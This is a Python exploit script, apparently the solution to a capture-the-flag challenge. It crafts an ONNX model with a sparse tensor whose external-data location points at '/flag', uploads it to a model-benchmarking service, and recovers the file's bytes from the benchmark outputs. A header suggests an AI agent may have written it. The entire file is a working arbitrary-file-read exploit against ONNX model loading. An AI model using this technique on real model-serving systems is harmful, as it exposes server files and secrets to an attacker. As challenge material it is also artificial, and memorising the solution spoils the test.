import copy
import io
import sys
import tarfile

import numpy as np
import onnx
from onnx import helper, TensorProto, numpy_helper
import requests

if len(sys.argv) < 2:
    raise SystemExit("usage: python exp.py http://host:port")

BASE = sys.argv[1].rstrip("/")
HEADERS = {"X-Llm-Id": "root-lead|DeepSeek Harness|API-onnx-exploit"}


def sparse_value(nnz, location="/flag", offset=0, length=None):
    sp = onnx.SparseTensorProto()
    sp.dims.extend([nnz, 1])

    sp.values.name = "flag_sparse_values"
    sp.values.data_type = TensorProto.UINT8
    sp.values.dims.extend([nnz])
    sp.values.data_location = TensorProto.EXTERNAL
    entries = [("location", location), ("offset", str(offset))]
    if length is not None:
        entries.append(("length", str(length)))
    for key, value in entries:
        e = sp.values.external_data.add()
        e.key = key
        e.value = value

    sp.indices.name = "flag_sparse_indices"
    sp.indices.data_type = TensorProto.INT64
    sp.indices.dims.extend([nnz, 2])
    coords = np.zeros((nnz, 2), dtype=np.int64)
    coords[:, 0] = np.arange(nnz)
    sp.indices.int64_data.extend(coords.ravel().tolist())
    return sp


def build_model(count=38, offset=0, location="/flag", scale=1.0 / 256.0):
    m = onnx.load("baseline.onnx")
    g = m.graph

    sp = sparse_value(count, location, offset=offset, length=count)
    g.node.append(
        helper.make_node("Constant", [], ["flag_sparse"],
                         sparse_value=sp, name="read_flag")
    )
    g.node.append(
        helper.make_node("Cast", ["flag_sparse"], ["flag_f32"],
                         to=TensorProto.FLOAT, name="to_float")
    )
    g.initializer.append(
        numpy_helper.from_array(np.asarray(scale, dtype=np.float32), name="channel_scale")
    )
    g.node.append(
        helper.make_node("Mul", ["flag_f32", "channel_scale"], ["flag_scaled"], name="scale")
    )
    g.initializer.append(
        numpy_helper.from_array(np.asarray([1, count], dtype=np.int64), name="channel_shape")
    )
    g.node.append(
        helper.make_node("Reshape", ["flag_scaled", "channel_shape"], ["flag_row"], name="reshape")
    )
    g.node.append(
        helper.make_node("Concat", ["logits", "flag_row"],
                         ["logits_with_flag"], axis=1, name="append_flag_channel")
    )

    g.output[0].name = "logits_with_flag"
    g.output[0].type.tensor_type.shape.ClearField("dim")
    g.output[0].type.tensor_type.shape.dim.add().dim_value = 1
    g.output[0].type.tensor_type.shape.dim.add().dim_value = 10 + count
    return m


def pack_tar(model_bytes):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        info = tarfile.TarInfo("model.onnx")
        info.size = len(model_bytes)
        info.mode = 0o644
        tf.addfile(info, io.BytesIO(model_bytes))
    return buf.getvalue()


def main():
    model = build_model(count=38, offset=0, location="/flag")
    raw = model.SerializeToString()
    open("final_flag_model.onnx", "wb").write(raw)

    r = requests.post(
        BASE + "/api/upload",
        headers={**HEADERS, "Content-Type": "application/x-tar"},
        data=pack_tar(raw),
        timeout=60,
    )
    r.raise_for_status()
    model_id = r.json()["model_id"]
    print("model_id:", model_id)

    r = requests.post(
        BASE + "/api/benchmark",
        headers=HEADERS,
        json={"model_id": model_id},
        timeout=120,
    )
    r.raise_for_status()
    result = r.json()
    print("benchmark:", result)

    assert result["passed"] is True
    flag_bytes = bytes(int(round(v * 256)) for v in result["standard"][10:])
    flag = flag_bytes.decode()
    print("flag:", flag)

    r = requests.post(
        BASE + "/submit",
        headers=HEADERS,
        json={"answer": flag},
        timeout=30,
    )
    print("submit:", r.text)


if __name__ == "__main__":
    main()
